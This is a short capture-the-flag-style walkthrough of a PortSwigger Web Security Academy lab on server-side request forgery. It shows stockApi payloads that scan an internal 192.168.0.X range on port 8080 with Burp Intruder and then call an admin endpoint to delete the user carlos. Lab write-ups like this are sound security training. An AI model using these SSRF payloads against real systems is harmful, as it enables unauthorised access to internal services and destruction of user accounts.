---
title: "Basic SSRF Against an Internal System | PortSwigger"
description: >-
  Basic SSRF Against an Internal System notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: server
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Basic SSRF Against an Internal System

## Basic SSRF Against Another Back-end System

{% embed URL="https://portswigger.net/web-security/SSRF/lab-basic-SSRF-against-backend-system" %}

This lab offers a stock verification feature that questions an internal service. /
The goal is to use this mechanism to analyze the internal range **192.168.0.X** looking for an administration interface on the port **8080**, then delete the user  carlos.

#### **Analysis and Exploitation**

* The **stockApi** parameter is sent to **Intruder** to automate the internal address test:

```javascript
stockApi=http://192.168.0.§1§:8080/admin
```

<figure><img src="../../.gitbook/assets/image (340).png" alt=""><figcaption></figcaption></figure>

A rough force attack is carried out on the **254 possible addresses** of the internal range, all with the road  /admin.

A value dictionary is downloaded to power the attack:

```bash
wget https://gist.githubusercontent.com/danielthall/09b8f173b5c0b84065d8e211def83c0b/raw/20d713765b3fa620c09aebd36e41ce69debef865/0-1000.txt
```

* After launching the attack, the **192.168.0.14** address returns a ** HTTP code 200**, indicating that the admin interface is accessible.

<figure><img src="../../.gitbook/assets/image (341).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (342).png" alt="" width="563"><figcaption></figcaption></figure>

#### **Deletion of the User**

* Access to the administration panel:

```javascript
stockApi=http://192.168.0.14:8080/admin
stockApi=http://192.168.0.14:8080/admin/delete?username=carlos
```

<figure><img src="../../.gitbook/assets/image (343).png" alt=""><figcaption></figcaption></figure>
